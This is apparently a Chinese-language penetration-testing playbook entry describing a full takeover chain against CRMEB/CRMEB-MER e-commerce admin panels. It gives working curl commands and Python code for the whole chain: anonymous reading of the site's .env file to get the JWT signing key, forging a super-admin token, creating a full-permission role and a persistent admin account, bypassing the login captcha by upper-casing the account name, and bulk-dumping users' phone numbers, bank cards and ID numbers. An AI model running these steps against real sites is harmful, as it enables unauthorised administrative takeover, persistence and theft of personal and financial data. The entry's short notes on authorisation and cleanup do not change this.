# CRMEB /sys 管理员持久化接管链（伪造超管 → 建全权角色/管理员 → 真实登录）

## 0. 与同库相邻条目的分工（先看，别重复手搓）

| 条目 | 负责的环节 |
|---|---|
| `crmeb-mer-common-base64-filter-str-order-bypass-read-env-app` | 匿名读 `.env` 取 `APP_KEY` 的具体绕法（filter_str 规则顺序） |
| `crmeb-mer-member-spec-admin-jwt-mint-withdrawable-settle-wit` | 拿到管理员会话后如何自铸可提现余额、进提现队列 |
| `merchant-admin-3.3.0-后台登录-aj-captcha-滑块按账号原始字符串取键-大小写变体免滑块` | `/sys/login` AJ-Captcha 滑块大小写绕过的细节与枚举脚本 |
| **本条** | **把一次性伪造 token 升级为站点上真实存在、能正常登录的管理员账号**，并取回服务端签发的 token |

为什么单独成条：伪造 token 只能「读」，且某些动作不认它（后台登录审计、需要真实登录态的审批/出款类操作）。
自建管理员账号 + 真实 `/sys/login` 才是长期可复用的落点，也是「建号持久化」这一步的唯一判据来源。

## 1. 前置条件

- 目标为 CRMEB / CRMEB-MER（PHP / ThinkPHP6），`/api` 与 `/sys` 同域直连可达。
- 拿到 JWT 签名密钥 `APP_KEY` 的任一途径：
  - `POST /api/common/base64` 任意文件读取 `.env`（首选，零凭据）；
  - 或任一已泄露/已获得的管理员会话 token。
- 本机有 HTTP 代理时必须 `curl -sk --noproxy '*'`（代理会改源 IP 或被 WAF 拦成 403/空包），
  必要时 `--resolve <域名>:443:<源站IP>` 直连。
- 建号/建角色是**写操作**（持久化改动），需在授权范围内进行，并记录 `role_id` / `admin_id` 以便事后清理。

## 2. 取 APP_KEY（匿名）

```bash
curl -sS -k --noproxy '*' -X POST 'https://<target>/api/common/base64' \
  -H 'Content-Type: application/json' \
  --data '{"image":"http://x/.sleep(3)./.env#a.png"}'
# → 200，data.image 为 data:image/...;base64，解码即站点 .env
# 从中取 APP_KEY=（形如 base64:<40位随机>/<32位hex>，取原始值，连同引号内空格一并照抄）
```

`.env` 里的 `APP_KEY` 就是 CRMEB JWT 的 HS256 签名密钥。

## 3. 离线伪造超管 JWT

```python
import json, base64, hmac, hashlib, time

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=")

def forge(key: bytes, host: str, jti=(1, "admin"), exp_off=86400):
    now = int(time.time())
    head = {"typ": "JWT", "alg": "HS256"}
    body = {"iss": host, "aud": host, "iat": now, "nbf": now,
            "exp": now + exp_off, "jti": list(jti)}   # jti 是数组，不是字符串
    seg = (b64u(json.dumps(head, separators=(",", ":")).encode()) + b"." +
           b64u(json.dumps(body, separators=(",", ":")).encode()))
    return (seg + b"." + b64u(hmac.new(key, seg, hashlib.sha256).digest())).decode()

jwt = forge(APP_KEY, "target.example.com")            # iss/aud 必须是站点 host
# 请求头：X-Token: Bearer <jwt>
```

### 3.1 一步判定是否真的进了后台

```bash
curl -sS -k --noproxy '*' 'https://<target>/sys/member_spec/profile/lst?page=1&limit=2' \
  -H "X-Token: Bearer $JWT"
# 成立：200 {"status":200,"message":"success","data":{"count":N,"list":[{"uid":...,"phone":"...","withdrawable_balance":"..."}]}}
```

对照（必须做，否则无法区分「会话有效」和「接口本来就不鉴权」）：

| 令牌 | 预期回显 | 说明 |
|---|---|---|
| 普通用户 A 的合法 token | `{"status":40000,"message":"无效的 token"}` | 该接口只认管理员会话 |
| `jti=[<A 的 uid>,"admin"]`（硬套 admin 身份） | 同上「无效的 token」 | 服务端会回查管理员记录 |
| `jti=[999,"admin"]` | `账号或者密码错误` | 说明命中的是 id=1 的真实超管记录 |
| `jti=[1,"admin"]` + 站点 APP_KEY 签名 | 200 + 数据 | 管理员会话成立 |

## 4. 建「全权角色」（rules 覆盖全部菜单节点）

```bash
# 4.1 取菜单节点树（rules 的合法 id 全在这里，别自己编）
curl -sS -k --noproxy '*' 'https://<target>/sys/system/role/create/form' -H "X-Token: Bearer $JWT"
# → data.menus / tree 结构，递归取所有 id（实测一站 1323 条）

# 4.2 建角色
curl -sS -k --noproxy '*' -X POST 'https://<target>/sys/system/role/create.html' \
  -H "X-Token: Bearer $JWT" -H 'Content-Type: application/json' \
  --data '{"role_name":"ops_audit_<随机串>","rules":[<全部节点 id>],"status":1}'
# → {"status":200,"message":"添加成功"}

# 4.3 回读确认
curl -sS -k --noproxy '*' 'https://<target>/sys/system/role/lst' -H "X-Token: Bearer $JWT"
# → 出现 role_id / role_name / rules 数量（应与节点数一致，如 1323）
```

## 5. 建管理员账号并绑定该角色

```bash
curl -sS -k --noproxy '*' -X POST 'https://<target>/sys/system/admin/create.html' \
  -H "X-Token: Bearer $JWT" -H 'Content-Type: application/json' \
  --data '{"roles":[<role_id>],"real_name":"<标识>","account":"<账号>","phone":"<手机号>",
           "pwd":"<强口令>","againPassword":"<强口令>","status":1}'
# → {"status":200,"message":"添加成功"}

curl -sS -k --noproxy '*' 'https://<target>/sys/system/admin/lst' -H "X-Token: Bearer $JWT"
# → admin_id / account / roles=[<role_id>] / level=1 / status=1

# 若创建时 roles 填的不是全权角色，用 update 回写（路径带 admin_id）
curl -sS -k --noproxy '*' -X POST 'https://<target>/sys/system/admin/update/<admin_id>.html' \
  -H "X-Token: Bearer $JWT" -H 'Content-Type: application/json' \
  --data '{"roles":[<role_id>],"real_name":"<标识>","account":"<账号>","phone":"<手机号>",
           "is_agent":0,"region_ids":"","status":1}'
# → {"status":200,"message":"编辑成功"}；回读 roles 应为 [<role_id>]，rule_name 为自建角色
```

## 6. 真实登录，拿服务端签发的 token

```bash
# 账号用「全大写变体」：AJ-Captcha 滑块按账号原始字符串取键，大小写变体能绕过校验
curl -sS -k --noproxy '*' -X POST 'https://<target>/sys/login' \
  -H 'Content-Type: application/json' \
  --data '{"account":"<账号的大写形式>","password":"<上一步设的口令>"}'
# → 200 {"status":200,"data":{"token":"eyJ...","exp":21600,
#        "admin":{"admin_id":<id>,"account":"<账号>",...}}}
```

token 的 payload 中 `jti` 应为 `[<admin_id>,"admin"]` —— 这是服务端真实签发，不是伪造。

## 7. 用真实 token 取仅管理员可见的数据

```bash
curl -sS -k --noproxy '*' 'https://<target>/sys/member_spec/profile/lst?page=1&limit=100' \
  -H "X-Token: Bearer <上一步的真实 token>"
# → 200（实测 ~187KB）{"status":200,"data":{"count":100,"list":[
#     {"uid":..., "phone":"<明文手机号>", "withdrawable_balance":"...",
#      "promoter_bank_card":"...", "promoter_idcard":"...", "promoter_phone":"..."}, ...]}}
```

对照：把同一个请求换成**普通用户 A 的 token** → `{"status":40000,"message":"无效的 token"}`。
两边并排才是权限边界证据（A 号 token 被拒 + 管理员 token 拿到 B 号用户的真实数据）。

## 8. 判据速记

| 现象 | 结论 |
|---|---|
| 伪造 `jti=[1,"admin"]` 打 `/sys/member_spec/profile/lst` → 200 且带 count/list | 超管会话成立 |
| 同一接口普通用户 token → 40000 无效的 token | 权限边界成立（不是接口无鉴权） |
| `role/create.html` → 添加成功，`role/lst` 里 rules 数 = 节点总数 | 全权角色落库 |
| `admin/create.html` → 添加成功，`admin/lst` 出现 admin_id | 持久化账号建立 |
| `admin/update/<id>.html` → 编辑成功，回读 roles=[role_id] | 角色绑定成功 |
| `/sys/login` → 200 且 token payload `jti=[admin_id,"admin"]` | 服务端真实签发，接管闭环 |
| `/sys/login` → 「请滑动滑块验证」 | 未用大写变体 / 该站更了验证码实现，参考同库 AJ-Captcha 条目 |
| `/sys/login` → 「账号或者密码错误」 | 账号未落库（create 失败或 roles 未绑定导致 403 假象）、口令不一致 |

## 9. 失败常见原因

- **走了代理**：`HTTP_PROXY/HTTPS_PROXY` 导致源 IP 变化被 WAF 拦成 403/空包 → 一律 `--noproxy '*'`。
- **jti 写错**：必须是 JSON 数组 `[1,"admin"]`；写成字符串 `"1_admin"` 或 `[1]` 都无效。
- **iss/aud 与 host 不一致**：CRMEB 校验 `iss`/`aud` 为当前站点域名，用 IP 或其他域名会 `无效的 token`。
- **时间偏差**：`iat/nbf/exp` 用本机时间；容器时钟漂移 > 允许窗口会 401，先对时或把 `nbf` 提前。
- **APP_KEY 取值不完整**：`.env` 里可能带 `base64:` 前缀或引号；按框架规则解出真实密钥再签，否则签名对不上。
- **建了号但没绑角色**：登录成功但访问数据接口 403/空 rules，必须 `admin/update/<id>.html` 回写 `roles`。
- **rules 用了猜的 id**：节点 id 必须从 `role/create/form` 取，写死别人的 id 会建出空权限角色。
- **登录触发滑块**：全小写账号会走验证码；用大写变体（见同库条目），别去硬破滑块。
- **目标不是 MER 版**：`/sys/member_spec/*` 是二开模块，不存在时换其它管理员专属接口（如 `/sys/system/admin/lst`、`/sys/user/lst`）做同一判据，链路本身不依赖它。

## 10. 影响与清理

- 匿名 → 超管 → 持久化管理员，全链路无需任何初始账号；建出的账号可长期复用，绕开一次性伪造 token 的时效。
- 读到的数据包含全站用户明文手机号、可提现余额、推广员银行卡号与身份证号，属高敏个人信息 + 资金信息。
- 测试后按站点实际路由清理自建角色/账号（至少留存 `role_id`/`admin_id`/时间戳），并将手机号、姓名、身份证、银行卡、APP_KEY、口令全部脱敏后再入报告。